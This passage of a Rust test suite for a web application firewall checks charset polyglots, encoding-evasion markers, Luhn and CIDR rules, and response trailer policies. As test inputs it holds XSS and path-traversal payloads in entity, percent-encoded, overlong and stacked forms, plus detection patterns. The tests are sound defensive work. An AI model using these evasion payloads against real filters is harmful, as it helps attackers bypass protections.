    // signature-sniffed UTF-16LE reading of the same bytes is a different,
    // benign document whose string holds the ASCII middle as wide characters.
    let plugin = container_json_path_waf("0.user.bio", "contains", "forbidden-canary", &[]);
    let polyglot = |middle: &str| -> Vec<u8> {
        assert!(middle.len().is_multiple_of(2));
        let mut body = encode_utf16(r#"[{"x":""#, false);
        body.extend_from_slice(middle.as_bytes());
        body.extend(encode_utf16(r#""}]"#, false));
        body
    };
    let forbidden = polyglot(r#"", "user":{"bio":"forbidden-canary"},"y":""#);
    let benign = polyglot(r#"", "user":{"bio":"ordinary"},"y":""#);
    for content_type in ["application/json", "text/plain"] {
        assert_json_path_verdicts(
            &plugin,
            content_type,
            std::slice::from_ref(&forbidden),
            std::slice::from_ref(&benign),
        )
        .await;
    }
    // Declared UTF-16LE, the backend reads the wide document: benign. So is
    // declared UTF-16 text with non-ASCII content. A quoted charset value is
    // the same declaration.
    for content_type in [
        "application/json; charset=utf-16le",
        "application/json; charset=\"utf-16le\"",
        "application/json;charset=UTF-16LE",
    ] {
        assert_json_path_verdicts(
            &plugin,
            content_type,
            &[],
            &[
                forbidden.clone(),
                encode_utf16(r#"[{"user":{"bio":"łódź • ordinary"}}]"#, false),
            ],
        )
        .await;
    }
    // Only the exact canonical `type/subtype; charset=<wide label>` declares
    // a wide reading. Anything else — an empty or extra parameter (ASP.NET
    // Core stops reading parameters at an empty one and defaults to UTF-8),
    // a `charset` inside another parameter's quoted value, a duplicate, an
    // alias label, malformed quoting — declares nothing, so the NUL-skipping
    // reading is read and the hidden value hits.
    for content_type in [
        "application/json;;charset=utf-16le",
        "application/json; ;charset=utf-16le",
        "application/json;\t; charset=\"UTF-16LE\"",
        "application/json; charset=utf-16le; x=1",
        "application/json; x=1; charset=utf-16le",
        "application/json; profile=\";charset=utf-16le\"",
        "application/json; charset=utf-16le; profile=\";charset=utf-8\"",
        "application/json; charset=utf-16le; charset=utf-16le",
        "application/json; charset=utf-16le; broken",
        "application/json; charset=\"utf-16le",
        "application/json; charset=\"utf\\-16le\"",
        "application/json; charset=unicode",
    ] {
        assert_json_path_verdicts(&plugin, content_type, std::slice::from_ref(&forbidden), &[])
            .await;
    }
    // Two `Content-Type` field lines are folded into one comma-separated
    // value, which is not canonical either (admitted here through
    // `inspect_binary_body`).
    let binary_plugin = waf(json!({
        "include_default_rules": false,
        "inspect_binary_body": true,
        "custom_rules": [{
            "id": "CUSTOM-JSON-CANARY",
            "category": "custom",
            "severity": "high",
            "target": { "type": "body_json_path", "path": "0.user.bio" },
            "match_kind": "contains",
            "pattern": "forbidden-canary",
            "action": "enforce"
        }]
    }))
    .unwrap();
    assert_json_path_verdicts(
        &binary_plugin,
        "application/json, application/json; charset=utf-16le",
        std::slice::from_ref(&forbidden),
        &[],
    )
    .await;
}

#[tokio::test]
async fn body_json_path_lenient_work_is_bounded_per_body_and_fails_closed() {
    // Every lenient reading of one body shares one work budget. A body whose
    // opening checks would rescan the same long comment at every token
    // exhausts it and fails closed instead of costing quadratic time.
    let plugin = enforcing_json_path_waf(false);
    let rescans = format!("null {}", "// ".repeat(20_000)).into_bytes();
    assert_json_path_verdicts(&plugin, "text/plain", &[rescans], &[]).await;

    // So does a framed stream of many refused messages: the budget is per
    // body, not per message.
    let mut many = Vec::new();
    for _ in 0..2_000 {
        many.extend(rpc_frame(0x00, &[b'['; 128]));
    }
    assert_json_path_verdicts(&plugin, "application/grpc+json", &[many], &[]).await;

    // Ordinary prose of the same size stays well inside it.
    let prose = "plain words and more words ".repeat(2_500).into_bytes();
    assert_json_path_verdicts(&plugin, "text/plain", &[], &[prose]).await;
}

#[tokio::test]
async fn body_json_path_prefix_scan_does_not_judge_the_cut_document() {
    // A prefix scan cuts a valid document short by construction, so the
    // documented `scan_truncated` opt-out keeps forwarding it rather than
    // treating the cut as a refused document.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": 1024,
        "on_body_too_large": "scan_truncated",
        "custom_rules": [{
            "id": "CUSTOM-JSON-CANARY",
            "category": "custom",
            "severity": "high",
            "target": { "type": "body_json_path", "path": "user.bio" },
            "match_kind": "contains",
            "pattern": "forbidden-canary",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let body = format!(
        r#"{{"user":{{"bio":"ordinary"}},"pad":"{}"}}"#,
        "x".repeat(4096)
    );
    let (result, ctx) =
        scan_body_with_content_type(&plugin, "application/json", body.as_bytes()).await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.contains_key("waf.rule_hits"));
    assert_eq!(
        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true")
    );

    // The whole body fits: the same refused grammar is judged.
    let (result, ctx) = scan_body_with_content_type(
        &plugin,
        "application/json",
        br#"{"user":{"bio":"ordinary"},"n":1e400}"#,
    )
    .await;
    assert!(json_path_rule_hit(&result, &ctx));
}

#[tokio::test]
async fn body_luhn_and_cidr_rules_scan_decoded_variants() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [
            {
                "id": "CUSTOM-LUHN-BODY",
                "name": "encoded payment card",
                "category": "custom",
                "severity": "high",
                "target": "body_text",
                "match_kind": "luhn",
                "action": "enforce"
            },
            {
                "id": "CUSTOM-CIDR-BODY",
                "name": "encoded private address",
                "category": "custom",
                "severity": "high",
                "target": "body_text",
                "match_kind": "cidr",
                "pattern": "10.0.0.0/8",
                "action": "enforce"
            }
        ]
    }))
    .unwrap();
    let mut luhn_ctx = ctx("POST", "/submit");
    luhn_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = luhn_ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(
            &mut luhn_ctx,
            &headers,
            b"card=4111 1111 1111 111&#49;",
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        luhn_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-LUHN-BODY"))
    );

    let mut cidr_ctx = ctx("POST", "/submit");
    cidr_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = cidr_ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut cidr_ctx, &headers, b"ip=10&#46;1&#46;2&#46;3")
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        cidr_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-CIDR-BODY"))
    );
}

#[tokio::test]
async fn decoded_body_rules_scan_lossy_utf8_bodies() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [
            {
                "id": "CUSTOM-SCRIPT-LOSSY",
                "name": "encoded script marker",
                "category": "custom",
                "severity": "high",
                "target": "body_text",
                "match_kind": "contains",
                "pattern": "<script",
                "action": "enforce"
            },
            {
                "id": "CUSTOM-LUHN-LOSSY",
                "name": "payment card in lossy text body",
                "category": "custom",
                "severity": "high",
                "target": "body_text",
                "match_kind": "luhn",
                "action": "enforce"
            }
        ]
    }))
    .unwrap();

    let mut encoded_ctx = ctx("POST", "/submit");
    encoded_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = encoded_ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(&mut encoded_ctx, &headers, b"\xffq=%3Cscript%3E")
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        encoded_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-SCRIPT-LOSSY"))
    );

    let mut luhn_ctx = ctx("POST", "/submit");
    luhn_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = luhn_ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(&mut luhn_ctx, &headers, b"\xff4111111111111111")
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        luhn_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-LUHN-LOSSY"))
    );
}

#[tokio::test]
async fn body_overlong_utf8_marker_is_flagged_as_encoding_evasion() {
    // Regression for finding #40: the overlong-UTF8 / double-encoding /
    // null-byte markers were only checked on the URL/path, never on bodies.
    // An overlong-UTF8-encoded body payload is lossy-decoded to U+FFFD rather
    // than the dangerous char and previously raised no signal. The body
    // encoding-evasion check now flags it via the dedicated FE-ENCODING-002
    // overlong marker rule, so rule_modes and overrides for that rule apply.
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "FE-ENCODING-002",
            "name": "Overlong UTF-8 marker",
            "category": "encoding_evasion",
            "severity": "medium",
            "target": "full_url",
            "match_kind": "contains",
            "pattern": "%c0",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "text/plain".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, b"path=%c0%ae%c0%aetarget")
        .await;

    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected encoding-evasion enforce on body, got {other:?}"),
    }
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-ENCODING-002")),
        "overlong-UTF8 marker in a body must raise the encoding-evasion signal"
    );
}

#[tokio::test]
async fn body_double_encoding_marker_is_flagged_as_encoding_evasion() {
    // Companion to #40: a double-encoded marker (`%252e`) in a body — which
    // the URL-only check never inspected — is now flagged.
    let plugin = waf(json!({
        "rule_modes": { "FE-ENCODING-001": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "text/plain".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, b"file=%252e%252e%252fetc")
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-ENCODING-001"))
    );
}

#[tokio::test]
async fn body_beyond_cap_stacked_encoding_is_flagged_as_encoding_evasion() {
    // Regression for finding #39: an encoding stacked deeper than the layered-
    // decode round cap never reduces to its literal payload, so the body regex
    // set could not see it. The residual-encoding check now surfaces it as an
    // encoding-evasion signal instead of forwarding it silently.
    let plugin = waf(json!({
        "rule_modes": { "FE-ENCODING-001": "enforce" }
    }))
    .unwrap();

    // Quadruply-nested HTML entity (`&amp;amp;amp;lt;` -> ... -> `&lt;` after
    // the cap, never reaching `<`). This isolates the residual-encoding logic
    // from finding #40's byte markers: the payload contains NO `%`, so the
    // overlong/double/null marker checks cannot fire — only the beyond-cap
    // residual signal can flag it.
    let mut deep_ctx = ctx("POST", "/submit");
    deep_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = deep_ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(
            &mut deep_ctx,
            &headers,
            b"q=&amp;amp;amp;lt;script&amp;amp;amp;gt;",
        )
        .await;
    match result {
        PluginResult::Reject { status_code, .. } => assert_eq!(status_code, 403),
        other => panic!("expected beyond-cap stacked encoding to be flagged, got {other:?}"),
    }
    assert!(
        deep_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-ENCODING-001"))
    );

    // A quad percent-encoded payload is also still encoded after the cap and is
    // flagged too (here both the residual and the `%25` double-encoding marker
    // apply, but the assertion only needs the FE-ENCODING signal to fire).
    let mut deep_pct = ctx("POST", "/submit");
    deep_pct
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = deep_pct.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(
            &mut deep_pct,
            &headers,
            b"q=%2525253Cscript%2525253Ealert(1)",
        )
        .await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        deep_pct
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-ENCODING-001"))
    );

    // Negative control: a body with no encoding markers and no deep stacking
    // must NOT raise the encoding-evasion signal (the residual check is precise
    // and does not false-positive on benign text). A bare `+` is a decodable
    // marker but decodes cleanly within the cap.
    let mut clean_ctx = ctx("POST", "/submit");
    clean_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let headers = clean_ctx.headers.clone();
    let result = plugin
        .on_final_request_body_with_context(&mut clean_ctx, &headers, b"q=hello+world")
        .await;
    assert!(matches!(result, PluginResult::Continue));
    assert!(
        clean_ctx
            .metadata
            .get("waf.rule_hits")
            .is_none_or(|hits| !hits.contains("FE-ENCODING-001")),
        "a body that decodes cleanly within the cap must not raise the residual signal"
    );
}

#[tokio::test]
async fn cidr_text_rules_are_scoped_to_their_configured_target() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-CIDR-HEADER",
            "name": "private forwarding address",
            "category": "custom",
            "severity": "high",
            "target": { "type": "header_values", "names": ["x-forwarded-for"] },
            "match_kind": "cidr",
            "pattern": "10.0.0.0/8",
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut query_ctx = ctx("GET", "/search");
    query_ctx.set_raw_query_string("ip=10.1.2.3".into());
    let result = plugin.authorize(&mut query_ctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(
        !query_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-CIDR-HEADER"))
    );

    let mut header_ctx = ctx("GET", "/search");
    header_ctx
        .headers
        .insert("x-forwarded-for".into(), "10.1.2.3".into());
    let result = plugin.authorize(&mut header_ctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        header_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-CIDR-HEADER")
    );
}

#[tokio::test]
async fn cidr_rules_match_common_ip_with_port_forms() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [
            {
                "id": "CUSTOM-CIDR-IPV4-PORT",
                "name": "private forwarding address with port",
                "category": "custom",
                "severity": "high",
                "target": { "type": "header_values", "names": ["x-forwarded-for"] },
                "match_kind": "cidr",
                "pattern": "10.0.0.0/8",
                "action": "enforce"
            },
            {
                "id": "CUSTOM-CIDR-IPV6-PORT",
                "name": "documentation ipv6 address with port",
                "category": "custom",
                "severity": "high",
                "target": { "type": "header_values", "names": ["x-forwarded-for"] },
                "match_kind": "cidr",
                "pattern": "2001:db8::/32",
                "action": "enforce"
            }
        ]
    }))
    .unwrap();

    let mut ipv4_ctx = ctx("GET", "/search");
    ipv4_ctx
        .headers
        .insert("x-forwarded-for".into(), "10.1.2.3:8443".into());
    let result = plugin.authorize(&mut ipv4_ctx).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ipv4_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-CIDR-IPV4-PORT")
    );

    let mut ipv6_ctx = ctx("GET", "/search");
    ipv6_ctx
        .headers
        .insert("x-forwarded-for".into(), "[2001:db8::1]:443".into());
    let result = plugin.authorize(&mut ipv6_ctx).await;
    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ipv6_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-CIDR-IPV6-PORT")
    );
}

#[tokio::test]
async fn response_header_cidr_rule_matches_without_regex_header_rules() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "custom_rules": [{
            "id": "CUSTOM-CIDR-RESP",
            "name": "private upstream header",
            "category": "custom",
            "severity": "medium",
            "target": "response_headers",
            "match_kind": "cidr",
            "pattern": "10.0.0.0/8",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/debug");
    let mut headers = HashMap::from([("x-upstream-ip".to_string(), "10.2.3.4".to_string())]);

    let result = plugin.after_proxy(&mut ctx, 200, &mut headers).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-CIDR-RESP")
    );
}

#[tokio::test]
async fn response_header_rules_request_buffered_grpc_web_trailer_policy() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "custom_rules": [{
            "id": "CUSTOM-RESP-HEADER-LEAK",
            "name": "blocked response metadata",
            "category": "custom",
            "severity": "high",
            "target": "response_headers",
            "match_kind": "contains",
            "pattern": "leak-secret",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let ctx = ctx("POST", "/grpc.Service/Method");

    assert!(plugin.requires_buffered_grpc_web_trailer_policy(&ctx));
    assert!(matches!(
        plugin.response_trailer_policy(),
        ResponseTrailerPolicy::RequestConditionalUnbounded
    ));
    assert!(plugin.request_applies_unbounded_response_trailer_policy(&ctx));
}

#[test]
fn inactive_response_header_inspection_does_not_govern_native_h3_trailers() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();

    assert!(matches!(
        plugin.response_trailer_policy(),
        ResponseTrailerPolicy::None
    ));
}

#[test]
fn monitor_only_response_header_rules_do_not_drop_native_h3_trailers() {
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "response_inspection": true,
        "custom_rules": [{
            "id": "CUSTOM-RESP-HEADER-GLOBAL-MONITOR",
            "name": "globally monitored response metadata",
            "category": "custom",
            "severity": "high",
            "target": "response_headers",
            "match_kind": "contains",
            "pattern": "leak-secret",
            "action": "enforce"
        }]
    }))
    .unwrap();

    assert!(matches!(
        plugin.response_trailer_policy(),
        ResponseTrailerPolicy::None
    ));
}

#[test]
fn enforce_mode_rejects_monitor_only_response_header_rules() {
    let err = Waf::new(&json!({
        "mode": "enforce",
        "include_default_rules": false,
        "response_inspection": true,
        "custom_rules": [{
            "id": "CUSTOM-RESP-HEADER-RULE-MONITOR",
            "name": "rule-monitored response metadata",
            "category": "custom",
            "severity": "high",
            "target": "response_headers",
            "match_kind": "contains",
            "pattern": "leak-secret",
            "action": "monitor"
        }]
    }))
    .unwrap_err();
    assert!(err.contains("no enabled enforcement path"));
    assert!(err.contains("default_rule_action"));
    assert!(err.contains("rule_modes"));
}

#[test]
fn response_header_anomaly_scoring_governs_native_h3_trailers() {
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "response_inspection": true,
        "scoring": { "enabled": true, "block_threshold": 1 },
        "custom_rules": [{
            "id": "CUSTOM-RESP-HEADER-SCORED",
            "name": "scored response metadata",
            "category": "custom",
            "severity": "high",
            "target": "response_headers",
            "match_kind": "contains",
            "pattern": "leak-secret",
            "action": "monitor"
        }]
    }))
    .unwrap();

    assert!(matches!(
        plugin.response_trailer_policy(),
        ResponseTrailerPolicy::RequestConditionalUnbounded
    ));
    assert!(
        plugin.request_applies_unbounded_response_trailer_policy(&ctx("GET", "/orders")),
        "a scoring configuration with no exemptions governs every request"
    );
}

/// A `global_exemptions` match means `after_proxy` returns before the
/// response-header scan, so the WAF inspects nothing for that request and its
/// trailer fail-closed arm must be inactive — the pre-governance behavior. Same
/// predicate `requires_buffered_grpc_web_trailer_policy` already uses.
#[test]
fn request_exempt_from_waf_keeps_its_backend_trailers() {
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "response_inspection": true,
        "global_exemptions": {
            "paths": ["/internal/*"],
            "methods": ["OPTIONS"],
            "ips": ["198.51.100.0/24"],
            "consumers": ["trusted-partner"],
            "match": "any"
        },
        "custom_rules": [{
            "id": "CUSTOM-RESP-HEADER-EXEMPT",
            "name": "blocked response metadata",
            "category": "custom",
            "severity": "high",
            "target": "response_headers",
            "match_kind": "contains",
            "pattern": "leak-secret",
            "action": "enforce"
        }]
    }))
    .unwrap();

    // The config-time declaration stays enforcing — the exemption is decided per
    // request, never frozen into the cache generation.
    assert!(matches!(
        plugin.response_trailer_policy(),
        ResponseTrailerPolicy::RequestConditionalUnbounded
    ));

    let governed = ctx("GET", "/orders");
    assert!(
        plugin.request_applies_unbounded_response_trailer_policy(&governed),
        "a non-exempt request must stay governed and fail closed"
    );
    assert!(
        plugin.requires_buffered_grpc_web_trailer_policy(&governed),
        "the two trailer-policy predicates must agree on a governed request"
    );

    let by_path = ctx("GET", "/internal/metrics");
    let by_method = ctx("OPTIONS", "/orders");
    let mut by_ip = ctx("GET", "/orders");
    by_ip.client_ip = "198.51.100.7".to_string();
    // Consumer identity only exists after authentication, which is exactly why
    // the resolution is deferred to the finalized request context.
    let mut by_consumer = ctx("GET", "/orders");
    by_consumer.identified_consumer = Some(std::sync::Arc::new(consumer_named("trusted-partner")));

    for exempt in [by_path, by_method, by_ip, by_consumer] {
        assert!(
            !plugin.request_applies_unbounded_response_trailer_policy(&exempt),
            "exempt {} {} must preserve its backend trailers",
            exempt.method,
            exempt.path
        );
        assert!(
            !plugin.requires_buffered_grpc_web_trailer_policy(&exempt),
            "the two trailer-policy predicates must agree on an exempt request"
        );
    }
}

/// Monitor-only configurations never reach the conditional arm at all: they stay
/// `None` at config time, so an exempt request and a governed request behave
/// identically and no trailer is ever dropped.
#[test]
fn monitor_only_waf_declares_no_conditional_trailer_policy() {
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "response_inspection": true,
        "global_exemptions": { "paths": ["/internal/*"] },
        "custom_rules": [{
            "id": "CUSTOM-RESP-HEADER-MONITOR-EXEMPT",
            "name": "monitored response metadata",
            "category": "custom",
            "severity": "high",
            "target": "response_headers",
            "match_kind": "contains",
            "pattern": "leak-secret",
            "action": "enforce"
        }]
    }))
    .unwrap();

    assert!(matches!(
        plugin.response_trailer_policy(),
        ResponseTrailerPolicy::None
    ));
}

#[tokio::test]
async fn response_header_rules_do_not_request_grpc_web_trailer_policy_when_exempt() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "global_exemptions": { "paths": ["/grpc.Service/*"] },
        "custom_rules": [{
            "id": "CUSTOM-RESP-HEADER-LEAK",
            "name": "blocked response metadata",
            "category": "custom",
            "severity": "high",
            "target": "response_headers",
            "match_kind": "contains",
            "pattern": "leak-secret",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let ctx = ctx("POST", "/grpc.Service/Method");

    assert!(!plugin.requires_buffered_grpc_web_trailer_policy(&ctx));
}

#[tokio::test]
async fn response_body_inspection_is_off_by_default() {
    let plugin = waf(json!({ "mode": "monitor" })).unwrap();
    let ctx = ctx("GET", "/");
    assert!(!plugin.requires_response_body_buffering());
    assert!(!plugin.should_buffer_response_body(&ctx));
}

#[tokio::test]
async fn response_body_scan_detects_sensitive_data_when_enabled() {
    let plugin = waf(json!({
        "response_inspection": true,
        "response_body_inspection": true,
        "rule_modes": { "FE-DATA-LEAK-006": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/debug");
    let headers = HashMap::from([("content-type".to_string(), "text/plain".to_string())]);

    let result = plugin
        .finalize_client_visible_response_body(
            &mut ctx,
            200,
            &headers,
            b"-----BEGIN PRIVATE KEY-----\nsecret\n-----END PRIVATE KEY-----",
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-DATA-LEAK-006"))
    );
}

#[tokio::test]
async fn response_luhn_and_cidr_rules_scan_decoded_variants() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [
            {
                "id": "CUSTOM-LUHN-RESP",
                "name": "encoded response payment card",
                "category": "custom",
                "severity": "high",
                "target": "response_body",
                "match_kind": "luhn",
                "action": "enforce"
            },
            {
                "id": "CUSTOM-CIDR-RESP-BODY",
                "name": "encoded response private address",
                "category": "custom",
                "severity": "high",
                "target": "response_body",
                "match_kind": "cidr",
                "pattern": "10.0.0.0/8",
                "action": "enforce"
            }
        ]
    }))
    .unwrap();
    let headers = HashMap::from([("content-type".to_string(), "text/plain".to_string())]);

    let mut luhn_ctx = ctx("GET", "/debug");
    let result = plugin
        .finalize_client_visible_response_body(
            &mut luhn_ctx,
            200,
            &headers,
            b"card=4111 1111 1111 111&#49;",
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        luhn_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-LUHN-RESP"))
    );

    let mut cidr_ctx = ctx("GET", "/debug");
    let result = plugin
        .finalize_client_visible_response_body(
            &mut cidr_ctx,
            200,
            &headers,
            b"ip=10&#46;2&#46;3&#46;4",
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        cidr_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-CIDR-RESP-BODY"))
    );
}

#[tokio::test]
async fn decoded_response_body_rules_scan_lossy_utf8_bodies() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [{
            "id": "CUSTOM-RESP-LOSSY",
            "name": "encoded response marker",
            "category": "custom",
            "severity": "high",
            "target": "response_body",
            "match_kind": "contains",
            "pattern": "<script",
            "action": "enforce"
        }]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/debug");
    let headers = HashMap::from([("content-type".to_string(), "text/plain".to_string())]);

    let result = plugin
        .finalize_client_visible_response_body(&mut ctx, 200, &headers, b"\xffq=%3Cscript%3E")
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-RESP-LOSSY"))
    );
}

#[tokio::test]
async fn uppercase_html_entities_are_decoded_for_body_rules() {
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001-B": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "text/html".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            b"&LT;script&GT;alert(1)&LT;/script&GT;",
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-XSS-001-B"))
    );
}

#[tokio::test]
async fn decoded_body_rules_scan_leading_zero_numeric_html_entities() {
    let plugin = waf(json!({
        "rule_modes": { "FE-XSS-001-B": "enforce" }
    }))
    .unwrap();
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "text/html".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(
            &mut ctx,
            &headers,
            b"&#000000060;script&#000000062;alert(1)&#000000060;/script&#000000062;",
        )
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert!(
        ctx.metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("FE-XSS-001-B"))
    );
}

#[tokio::test]
async fn literal_match_kind_is_case_sensitive_substring_on_body() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-LIT",
            "name": "literal marker",
            "category": "custom",
            "severity": "high",
            "target": "body_text",
            "match_kind": "literal",
            "pattern": "EVIL-LITERAL",
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut clean_ctx = ctx("POST", "/custom");
    clean_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let clean_headers = clean_ctx.headers.clone();
    let clean_result = plugin
        .on_final_request_body_with_context(&mut clean_ctx, &clean_headers, b"nope")
        .await;
    assert!(matches!(clean_result, PluginResult::Continue));
    assert!(!clean_ctx.metadata.contains_key("waf.rule_hits"));

    let mut exact_ctx = ctx("POST", "/custom");
    exact_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let exact_headers = exact_ctx.headers.clone();
    let exact_result = plugin
        .on_final_request_body_with_context(
            &mut exact_ctx,
            &exact_headers,
            b"prefix EVIL-LITERAL suffix",
        )
        .await;
    assert!(matches!(exact_result, PluginResult::Reject { .. }));
    assert_eq!(
        exact_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-LIT")
    );

    let mut folded_ctx = ctx("POST", "/custom");
    folded_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let folded_headers = folded_ctx.headers.clone();
    let folded_result = plugin
        .on_final_request_body_with_context(&mut folded_ctx, &folded_headers, b"evil-literal")
        .await;
    assert!(matches!(folded_result, PluginResult::Continue));
    assert!(
        !folded_ctx
            .metadata
            .get("waf.rule_hits")
            .is_some_and(|hits| hits.contains("CUSTOM-LIT"))
    );
}

#[tokio::test]
async fn contains_match_kind_stays_case_insensitive_substring() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-CONTAINS",
            "name": "contains marker",
            "category": "custom",
            "severity": "high",
            "target": "body_text",
            "match_kind": "contains",
            "pattern": "EVIL-LITERAL",
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut folded_ctx = ctx("POST", "/custom");
    folded_ctx
        .headers
        .insert("content-type".into(), "text/plain".into());
    let folded_headers = folded_ctx.headers.clone();
    let folded_result = plugin
        .on_final_request_body_with_context(&mut folded_ctx, &folded_headers, b"evil-literal")
        .await;
    assert!(matches!(folded_result, PluginResult::Reject { .. }));
    assert_eq!(
        folded_ctx.metadata.get("waf.rule_hits").map(String::as_str),
        Some("CUSTOM-CONTAINS")
    );
}

#[tokio::test]
async fn regex_match_kind_honors_explicit_case_insensitive_flag() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "custom_rules": [{
            "id": "CUSTOM-REGEX-I",
            "name": "folded regex marker",
            "category": "custom",
            "severity": "high",
            "target": "body_text",
            "match_kind": "regex",
            "pattern": "(?i)EVIL-LITERAL",
            "action": "enforce"
        }]
    }))
    .unwrap();

    let mut folded_ctx = ctx("POST", "/custom");
